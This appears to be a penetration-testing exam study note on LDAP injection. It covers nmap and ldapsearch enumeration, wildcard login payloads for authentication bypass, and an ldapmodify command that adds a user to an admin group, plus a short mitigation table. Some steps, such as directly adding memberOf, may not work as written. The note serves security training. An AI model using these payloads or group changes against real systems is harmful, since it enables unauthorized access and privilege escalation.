---
tags:
  - cpts
  - penetration-testing
  - ldap-injection-attacks
date: "2023-11-09"
status: complete
difficulty: intermediate
---

# LDAP Injection Attacks

> **🎯 Objective:** Exploit LDAP injection vulnerabilities in web applications to bypass authentication and access sensitive directory information.

---

## 📋 Overview

LDAP (Lightweight Directory Access Protocol) injection attacks target web applications that use LDAP for authentication or user management. By injecting special characters into LDAP queries, attackers can bypass authentication mechanisms and manipulate directory searches to gain unauthorized access.

**Key Concepts:**
- LDAP Injection
- Authentication Bypass
- Information Disclosure
- Input Validation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p- -sC -sV --open --min-rate=1000 TARGET
```

**Expected results:**
- `80/tcp open http Apache httpd 2.4.41 (Ubuntu)`
- `389/tcp open ldap OpenLDAP 2.2.X - 2.3.X`

### Service-Specific Enumeration
```bash
ldapsearch -x -h TARGET -b "dc=example,dc=com" "(objectClass=*)"
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LDAP Injection Vulnerabilities | Unauthorized access to protected resources | High |
| Authentication Bypass | Administrative privilege escalation | Critical |
| Information Disclosure | User credentials and attributes disclosure | Medium |

### Misconfiguration Checklist
- [ ] Weak input validation in authentication forms
- [ ] Use of wildcard characters in queries
- [ ] Lack of parameterized query usage

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Authentication Bypass via LDAP Injection
```bash
# Navigate to login page
# URL: http://TARGET/

# LDAP injection payloads for authentication bypass:
Username: *
Password: *

# Alternative payloads:
Username: admin
Password: *

Username: *
Password: password
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
ldapsearch -x -h TARGET -b "dc=example,dc=com" "(memberOf=cn=admin,ou=groups,dc=example,dc=com)"
```

### Persistence & Lateral Movement
```bash
# Add user to admin group
ldapmodify -x -D "cn=admin,dc=example,dc=com" -w PASSWORD <<EOF
dn: cn=user1,ou=users,dc=example,dc=com
changetype: modify
add: memberOf
memberOf: cn=admin,ou=groups,dc=example,dc=com
EOF
```

---

## 🗺️ Exam Mental Model

```text
LDAP Injection -> Authentication Bypass -> Information Disclosure -> Privilege Escalation
```

> [!SUCCESS] LDAP Injection Rule of Thumb
> Always test authentication forms with wildcard characters to detect injection vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LDAP Injection | Log analysis for anomalous queries | Input validation and parameterized queries |
| Authentication Bypass | Monitor failed/successful logins | Least privilege principle |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LDAP injection can bypass authentication mechanisms.
> 2. Use wildcard characters to test for injection vulnerabilities.
> 3. Implement input validation and parameterized queries.

---

## 🔗 Related Topics

- [[LDAP-Basics]]
- [[Authentication-Methods]]
- [[Injection-Vulnerabilities]]

---

## 🧪 Practice

- [ ] HTB Room: LDAP Injection
- [ ] CTF Challenge: Web Application Security
- [ ] Reproduce exploit manually without tools